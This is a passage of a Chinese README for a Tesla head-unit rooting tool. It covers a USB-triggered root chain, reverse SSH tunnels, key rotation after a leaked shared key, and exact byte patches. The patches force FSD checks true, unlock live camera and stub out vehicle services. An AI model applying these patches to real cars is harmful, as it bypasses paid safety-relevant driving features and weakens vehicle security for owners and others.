车机的 root 登录私钥 **`id_tesla`**、反向隧道私钥 **`id_rev`** 和 **`host_rev_key`** 都不在仓库里，也**不再打进 dmg / zip**。首次运行（点「启动服务」/ 生成 fixip.sh）时由 `sshkey.py` 在本机用 `ssh-keygen -t ed25519 -N ""` 生成，放在 app 私有目录：

- macOS：`~/Library/Application Support/TeslaRootSSH/ssh/`
- Windows：`%APPDATA%\TeslaRootSSH\ssh\`

| 密钥 | 用途与存放范围 |
| --- | --- |
| `id_tesla` | 车机登录密钥。私钥留在本机，生成脚本包含其公钥。 |
| `id_rev` | 反向隧道认证密钥。私钥会写入对应的生成脚本或 SSH 镜像。 |
| `host_rev_key` | 本机反向 SSH 服务的主机私钥，保存在本机。 |

包含 `id_rev` 私钥的生成脚本、镜像和 U 盘应按凭据管理，避免共享或纳入版本控制。

**从旧版本升级（v1.1.10 及之前）必须轮换密钥。** v1.1.10 及更早的 dmg / zip 打包过同一把公开私钥，拿到旧发布物的人可以连上曾经跑过旧版 `fixip.sh` 的车机（同网段 / 同热点 / ZeroTier 内）。升级步骤：

1. 更新到新版本，点「启动服务」先生成本机新密钥；
2. 车机侧删掉旧公钥：`/home/tesla/.ssh/authorized_keys`、`/root/.ssh/authorized_keys`（还有 tesla.toolbox 的 `/opt/games/var/WebApp.tesla.toolbox/authorized_keys` 里那一行 `…IItNlI1mXE…`）；
3. 车机上跑一遍新生成的 `fixip.sh`（重新点「只启动 SSH 通道」或再把 U 盘插一次），新的公钥会被写进去；
4. 确认新密钥能登（`ssh -i ~/Library/Application\ Support/TeslaRootSSH/ssh/id_tesla -p 2200 root@127.0.0.1 id`），旧公钥已经登不上。

旧的 `id_rev` 也一样：新 `fixip.sh` 里写的是本机的新 `id_rev` 私钥，换完就作废。

---

## 结束使用与恢复

| 对象 | 结束后核对 |
| --- | --- |
| 电脑 | 停止后台服务，确认相关进程和监听已关闭。保留恢复所需的备份，对含凭据的生成物及日志按敏感文件管理。 |
| 车机 | 分别核对已改的配置、文件、服务和启动项。单项回滚只覆盖该项，重启也可能保留写入磁盘的配置和启动项。按原始记录核对，无法确认时交由授权服务处理。 |
| U 盘 | 单扇区备份只覆盖对应扇区。整盘写入模式需要另行保存的原始备份才能恢复旧数据，重新格式化也不能恢复原有文件。 |

## 实现细节与已知坑

### 车机补丁实现与验证记录

⑥ 页 A 区的「定位偏移」用 `qtcarserver.py` 反汇编 `QtCarServer` 重新算补丁偏移，需要 `capstone` + `pyelftools`：

```powershell
scripts\runtime\python.exe -m pip install capstone pyelftools
```

没装也能用——三处偏移会回落到内置表（仅适用固件 `2026.26.200.11`），但换固件后必须装依赖重新定位。

A 区的 GUI 守卫（`libQtCarGUI.so.1.0.0` 的三处）**不写死偏移**：车机上按 ELF 动态符号表（`.dynstr` → `.dynsym` → `st_value` 经 `PT_LOAD` 换算文件偏移）找 `VehicleUtils::hasMobileDashcamViewer` / `mobileDashcamViewerEnabled` / `WebcamSwitch::updateSwitch`，所以换固件也能自己定位；改法同上游 [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) `docs/remote-camera-p12-r211.md` 与 [tesla-cn-live-camera-mod](https://github.com/981773252/tesla-cn-live-camera-mod)：`hasMobileDashcamViewer` 里 `cmp ebp,0x434e` 后面的 `jne 0x27` 改 `eb 0x27`（取消 CN 排除、保留非 CN 分支），`mobileDashcamViewerEnabled` 入口 6 字节改 `b8 01 00 00 00 c3`（恒 true），`WebcamSwitch::updateSwitch` 里 `call …; test al,al; je` 的那条 `je` 抹成 `90 90`（无 premium 时不再禁用实时画面开关）。改完的库与 B 区库补丁组**共用同一份 `/home/tesla/car-menu/libGUI.patch` 副本**，偏移/原字节记在同目录 `gui_guard.json`（三处；旧版只记 has/en 两处的记录会只补定位 WebcamSwitch 并升成三处）；两边谁先回滚都会检查对方是否还在用这份副本，只有都不用了才 `umount` + 删副本。

**车机 `/bin/grep` 是 busybox，没有 `-b`。** 所以在车机上定位符号不能 `grep -aboF` 拿字节偏移。`mcu_mod.py` 的 `_sym_stname()` 顺序是：① 只有确认是 GNU grep 才用 `/usr/bin/grep -a -b -o -F`（`--version` 里含 GNU；车机 PATH 里 `/bin/grep` 会先命中 busybox，且 `/bin/grep` 与 `/usr/bin/grep` 是两个不同实体）；② 车机 busybox `strings -t d -n <len>` 在 `.dynstr` 切片里按名字精确匹配；③ 最后兜底 `od -An -v -tx1` 全段 hex + `awk index`。三条都只依赖车机自带命令。

**QtCarServer 的 `hasWebcamFeature` 也按符号动态定位**（`_gui_locate([("webcam", SYM_BIN_WEBCAM)], path=BINPATH)`）：在 QtCarServer 的 `.dynsym` 里找 `_ZN12VehicleUtils16hasWebcamFeatureEv`，入口 6 字节改 `b801000000c3`（上报 `VehicleConfig.webcam_supported` / `VehicleState.webcam_available` = true）。找不到只记一条警告，不挡主流程。

**实时哨兵（Live Camera）**：`mcu_mod.py --live` 做两件事 —— ① `/etc/sv/hermes-livestream/run` 里 `if /usr/bin/is-factory-gated 2>/dev/null; then sv once hermes-livestream; exit 0; fi` 整段 awk 去掉（原件备份 `/tmp/hl_run.orig`，改后 `/tmp/hl_run.patched` 校验无 `is-factory-gated` 且还有 `RunSandbox`），bind-mount 覆盖 run、`sv up hermes-livestream`；② `sdv GUI_mobileCameraAccessEnabled true`（带 10 次重试并用 `lv` 回读确认 `true`）。`--apply` 会顺带做这两步；`--live-revert` 单独还原（`sv down` → 卸挂载 → 删副本 → `sdv … false`）。手机端还要 LSPosed 模块 + `patched.bundle`，并开启哨兵模式（见参考仓库 `phone/LSPosedTeslaBundleHook`）。

**回滚卸载必须「先停服务、再逐层卸、失败 `umount -l` 兜底」。** 原来 `revert()` 只 `umount` 一次且没停服务：qtcar / qtcar-carserver 还映射着被覆盖的库/二进制 → `umount` 报 EBUSY，残层就留在 `/proc/mounts` 里，用户得反复点回滚才能卸掉一层。现在统一走 `_umount_all(target)`：循环最多 8 轮，每轮先数 `/proc/mounts` 里该目标有几层，`umount` 失败就 `umount -l` + `sleep 1` 重试，最后回报 `left=N`；调用方（`revert()` / `revert_gui()` / `revert_live()` / `car_patch.revert_lib()`）都先 `sv stop` 对应服务。`apply` 前也会先卸掉旧层，避免叠第二层。

B 区库补丁组（`car_patch.py` + `tesla_groups.py`）共六组二进制补丁（vent / theater / drivemodes / otahide / summon / fsd），全部改同一份 `/home/tesla/car-menu/libGUI.patch` 副本（另改 `libQtCarVAPI.patch`、`libQtCarUtils.patch`），所以做成了**共享副本 + 可组合补丁组**：每组只动自己的字节，回滚一组不会连带回滚其他组；组状态从副本目标字节回读判定（on / off / staged / partial），副本没人用时才卸载并删除。`noelon` 组走纯 shell 分支：把 17 个后台服务的 `run` 用 sleep 桩 bind-mount 覆盖，并把 odin 三个网络脚本改名（sed）。
`fsd` 组移植自上游 [ZZctines/tesla-infoz-fsd-control](https://github.com/ZZctines/tesla-infoz-fsd-control)：`VehicleUtils` / `DasUtils` 共 12 个 FSD 判定恒 true（GUI + VAPI 各 12 处、共 24 处，全部 `b0 01 c3 90 90`），偏移逐条与上游 `patches.txt` 的 od 期望核对一致，与其余五组偏移无冲突。
C 区 SR 显示增强（`sr_enhance.py` + `lane_smooth_data.py`）：**在车机上原地构建**，不搬 155 MB 资源包——只回传 ELF 头 8 KB 算段表布局、zip 中央目录 + 4 个目标条目（shader ~2 KB、三份 `m3_*_colors.tres` 各几百 B），本机改完把字节 `dd` 回车机上的 `/home/tesla/car-menu/libApVizGodot.new` / `ap_visualization.new`（28 处库补丁 + 段表/代码页 + zip 条目）。**构建全程 `apviz` 照常跑，只在最后换挂载时停 2 秒**（老版本在开头就 `sv stop apviz` 去 scp 310 MB，macOS OpenSSH 10 的 scp 默认走 SFTP 子系统而车机 sshd 没有 → 挂死在 900 s 超时，且十几分钟里 SR 画面全空、车模消失）。启用前校验副本尺寸（`2,627,856 B`）与 6 处关键字节（与上游 README 一致），失败自动把 `apviz` 拉回。`weights` hook 保留 `498bbf08070000`（reload scene 调用）不 NOP —— 之前把它一起 NOP 掉会让 `start_frame` 崩溃、车模消失。

C 区还有**路口鸟瞰**（上游 `junction_camera.py`）：左右车道数之和 ≥ 门限（`--side` 2 / 3，0 关）且停止线距离 0~25 m 时，自动切 SR 鸟瞰视角（camera pose 0x13），并绕开 3 s 视角锁定。实现是把上游 keystone 汇编的 3 块（0x141b10 的 129 B 决策块 + 0x142992 / 0x14193b 两处跳板）固化成数据写进 `lane_smooth_data.py`（`junc_code` / `junc_writes`），运行时不再需要 keystone；`--side` 只改代码块里那一个立即数字节。启用前先回读原版相机区 0x140540..0x141caf（约 6 KB）比对上游 `CAMERA_HASH`，不符即中止、不动任何字节；关键字节自检 6 → 10 处。

> 两组都**只在固件 `2026.26.200.11` 上验证过**；换固件前先在真机用「读取现状」比对哈希，不要盲点启用。

### 客户端实现与排查

**U 盘写入位置是 `总扇区数 - 2`，不是最后一个扇区。** Windows 版 `UsbDisk.PayloadOffset()` 按 `(设备长度 / 512 - 2) * 512` 算偏移，再对齐到真实扇区边界；macOS 版 `usbdisk.py` 同理。写错位置车机读不到，且**不会报错**。注意界面显示的 LBA 取自 `IOCTL_DISK_GET_LENGTH_INFO`，不是 WMI 的 `Win32_DiskDrive.Size` —— 后者在虚标容量的 U 盘上会和真实值差出几 MB。

**`catalog.tsv` 必须显式按 UTF-8 读。** Windows 上 Python 子进程 stdout 默认是 ANSI(CP936)，中文会变成 `????`。修法：`car_config.py` 开头 `os.name == "nt"` 时对 `sys.stdout/stderr` 调 `reconfigure(encoding="utf-8")`，`Backend.RunPython` 同时设 `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8`，读文件用 `Encoding.UTF8`。

**部署必须整体复制目录。** 只拷 `exe + dll` 会因缺 `System.Security.Principal.Windows.dll` 抛 `FileNotFoundException` 后静默退出。用 `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`。

**反向 SSH 的端口转发必须显式放行。** asyncssh 的 `SSHServer.server_requested()` 决定是否接受 `ssh -R`；不实现则车机 `ssh -R` 静默失败、`revwatch` 无限重试。本项目的放行条件是 `listen_host ∈ {127.0.0.1, localhost, ::1}` 且 `listen_port ∈ {2200, 2201}`。

**4K 逻辑扇区盘已处理（双平台）。** Windows 版 `UsbDisk.Write()` 先查 `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` 拿真实逻辑扇区大小；macOS 版 `usbdisk.disk_info()` 从 `diskutil info -plist` 取 `DeviceBlockSize`。两者都「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘也能写。Windows 写入用 `FILE_FLAG_WRITE_THROUGH`，两平台校验时都**关闭句柄重新打开再读**，绕开写缓存。失败信息带 Win32 错误码的中文说明（写保护 / 4Kn 参数错误 / 设备被占用 / 容量虚标）或首个不一致字节位置，不再统一报成「回读校验失败」。

**macOS 提权写盘走 AppleScript，引号必须用双引号。** `main.swift` 里 `do shell script <script> with administrator privileges` 的脚本串要用 `Backend.osaq()`（AppleScript 双引号字面量，转义 `\` 与 `"`），不能用 `Backend.q()`（shell 单引号）。后者在 AppleScript 里不是字符串定界符，会报 `syntax error: ... 却找到未知的记号 (-2741)`，界面上就显示成「❌ 制作失败」。

**多网卡时建议精确指定 IP。** 自动探测会把 VPN / Parallels / 各类虚拟网卡的私有 IP 都写进触发命令，车机会逐个 `curl`（每个 3 秒超时）。用 `--ips`（mac）或直接在 ①页选网卡（Windows）只写「车机同网段那台 PC 的 IP」，既快又稳。

**运行期文件一律不许写进 App 包（v1.1.13 起）。** 日志 `*.out` / `*.log`、`job.txt`、`remote/`、`fixip.sh`、`usb_diag_*.log` 以前都写在 `Contents/Resources/scripts/` 里——App 一启动服务，包内就多出文件，代码签名封条被写坏（`codesign --verify --deep --strict` 报 `a sealed resource is missing or invalid`）。封条一坏，macOS 的 TCC 就不再认「完全磁盘访问」勾选，于是 osascript 提权到 euid=0 后写 `/dev/rdiskN` 仍然 `Operation not permitted(1)`（报「两条写盘路径都被拒绝 … 已是 root 仍被拒，说明 TCC 未覆盖本进程」）。现在统一写到 app 私有目录 `~/Library/Application Support/TeslaRootSSH/run/`（win: `%APPDATA%\TeslaRootSSH\run\`，见 `sshkey.run_dir()` / `Backend.RunDir`），包里只留只读资源。验证：`codesign --verify --deep --strict /Applications/RootSSH.app` 应输出 `valid on disk`，且启动服务后仍然有效。

---

## 常见问题

**Q：状态一直显示「车机隧道 2200：未连接」？**
检查电脑和车机是否在同一可互通的 Wi-Fi；车机侧 `cat /home/tesla/revwatch.log` 看它试了哪些 IP；确认防火墙放行了 8000 / 2222。

**Q：换了 Wi-Fi 之后就不通了？**
需要重新制作 U 盘 —— 触发命令里写死了当时的 PC IP。落地过一次后也可以用「只启动 SSH 通道」+ 车机侧手动 `sh /home/tesla/fixip.sh`（新 IP 会被 `netinfo` 重新填进 `fixip.sh`）。

**Q：U 盘里的文件会不会被清空？**
200.x 的 `REMOVE_CMD` 链不会 —— 只写末尾 N-2 那一个 512 字节扇区，「恢复 U 盘原扇区」可以还原（会先备份到 `.bak`）。
**300.12 的 LVM 链会** —— 整盘写 128 MiB 镜像（读不出文件系统，需要重新格式化才能当普通 U 盘用）；所以它是单独一个按钮、写前弹确认，请用专用盘。

**Q：300.12 车机该点哪个按钮？200.11 呢？**
看车机「软件 → 版本号」：**2026.26.300.12 → ①页 2b 区「制作 300.12 LVM 触发盘（整盘写）」**（会清空该 U 盘；芯片选 AMD 或 Atom，代理默认 SSH 反连，想免网络验证就选扇区邮箱）；**2026.26.200.11 及以下 → 2 区 + 3 区「一键制作 U 盘并启动 SSH」**（只写末扇区，不清盘）。
同一支 U 盘不能两用：整盘写 128 MiB 会把末扇区的 `REMOVE_CMD` 载荷冲掉，而反过来 200.11 盘上也没有能被 `blkid` 认成 `LVM2_member` 的 LBA0。不确定固件就先在 300.12 的 2b 区选「扇区邮箱」盘（不动 PC 服务、插车 10 秒拔回来看 `--inspect` / 「LVM 盘检查」输出区有没有 `uid=0(root)`）来确认。

**Q：macOS 上 300.12 写盘报「读不到设备几何信息（/dev/disk4）（进程 euid=0）」？**
这不是权限问题（euid=0 说明提权成功），而是几何信息那一步没读到容量——旧版 `DiskWriter.geometry()` 只走 `open(/dev/diskN)+DKIOC ioctl` 一条路，盘被占 / 盘号变了 / open 被拒就整句失败。v1.1.10 起依次试三条路并把 errno 带出来：① `open` 双节点（`/dev/rdiskN` 与 `/dev/diskN`）+ `DKIOCGETBLOCKSIZE/BLOCKCOUNT`；② **IOKit 直接读 IOMedia 的 `Size`/`BlockSize`（不 open 设备节点，TCC 拒了 open 也能拿到容量）**；③ `diskutil info -plist`（`TotalSize`/`DeviceBlockSize`）。三路全挂才报错，并给出「节点在不在 / 是不是整盘 / 是不是分区或合成 APFS 容器 / 要不要刷新 U 盘」的排查文本。
另外 GUI 在提权前会复核 `selectedDisk` 节点是否还在（拔出或重新枚举后 `/dev/disk4` 可能已变成另一台设备），不在就自动刷新列表并提示重选。诊断命令：`Contents/MacOS/RootSSH --write-probe /dev/diskN`（输出 euid / CDHash / 两条 open 路径 errno / `geom_source`=`ioctl|iokit|diskutil` / `geom_err` / `geom_total` / `geom_bps`）。

**Q：②页的配置读出来是空的？**
隧道未连通时回落到内置 `catalog.tsv`（320 项，只有默认值没有当前值）。连通后走 `car_config.py --dump` 读车机真实值。

**Q：AI 页会不会把我的车机数据传出去？**
匹配候选在本地完成，匹配请求不向模型服务发送需求文本、候选列表或车机当前配置。点击「测试连接」会联系你填写的 API 端点，并在请求头发送 API Key。Windows 发送模型名和固定的 `ping` 消息，macOS 请求模型列表。Windows 页面把 API 配置保留在当前界面中。macOS 使用 `AppStorage` 将地址、Key 和模型保存在本机应用偏好设置中。测试结果或错误可能显示在界面上，远端服务的日志和数据保留由其运营方决定。

---

## 免责声明

本项目仅供**你自己拥有或获授权**车辆的安全研究与自用调试。

- 物理前提：能接触到车机 USB 口
- 适用前提：200.x 及以下固件支持 udev `REMOVE_CMD` 触发链（且 `libblkid` 会把 `E:xxx` 导出成环境变量）；2026.26.300.12 走 LVM PV 元数据触发链（`lvm_usb.py` / 2b 区按钮）；两条链都需实测
- 改动车机配置有风险，可能导致功能异常或 OTA 失败。**请先记下原始值，改完确认再离开**；程序在写入前会自动备份
- 研究结束请清理：车机上的 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf` 及开机自启；电脑上点「停止后台服务」或 `./run.sh stop`

因使用本项目产生的一切后果由使用者自行承担。
